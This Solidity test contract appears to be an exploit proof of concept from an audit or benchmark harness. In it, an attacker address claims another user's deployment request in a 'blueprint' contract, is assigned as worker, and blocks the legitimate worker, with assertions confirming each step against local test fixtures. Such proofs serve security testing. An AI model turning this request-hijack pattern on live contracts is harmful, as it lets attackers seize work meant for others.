// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L00_r1 is ExhibitHarness {
    string constant BASE64_PROPOSAL = "eyJ0eXBlIjoiREEiLCJsYXRlbmN5Ijo1LCJtYXhfdGhyb3VnaHB1dCI6MjB9";
    string constant SERVER_URL = "https://example.com";

    function _createDeploymentRequest(address user, bytes32 pid) private returns (bytes32 requestID) {
        vm.prank(user);
        requestID = blueprint.createProjectIDAndDeploymentRequest(pid, BASE64_PROPOSAL, SERVER_URL);
    }

    function _submitData(bytes32 pid, bytes32 rid) private pure returns (bytes memory) {
        return abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, rid);
    }

    function exploit() internal override {
        address user = address(0xB0B);
        address legitWorker = address(0xCAFE);
        address attacker = address(0xA11CE);

        _victim(user);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        vm.prank(legitWorker);
        blueprint.setWorkerPublicKey(hex"010203");

        bytes32 pidA = bytes32(uint256(0x1234));
        bytes32 pidB = bytes32(uint256(0x5678));
        bytes32 reqA = _createDeploymentRequest(user, pidA);
        bytes32 reqB = _createDeploymentRequest(user, pidB);

        vm.prank(legitWorker);
        bool okBefore = _probe("legitWorkerClaim", address(blueprint), _submitData(pidA, reqA));
        assertTrue(okBefore, "legitimate worker could not claim first request");

        vm.prank(attacker);
        bool claimed = blueprint.submitDeploymentRequest(pidB, reqB);
        assertTrue(claimed, "attacker could not claim request");

        (, address assignedWorker) = blueprint.requestDeploymentStatus(reqB);
        assertEq(assignedWorker, attacker, "attacker was not assigned as worker");

        vm.prank(legitWorker);
        bool okAfter = _probe("legitWorkerClaim", address(blueprint), _submitData(pidB, reqB));
        assertFalse(okAfter, "legitimate worker should be blocked");
    }
}
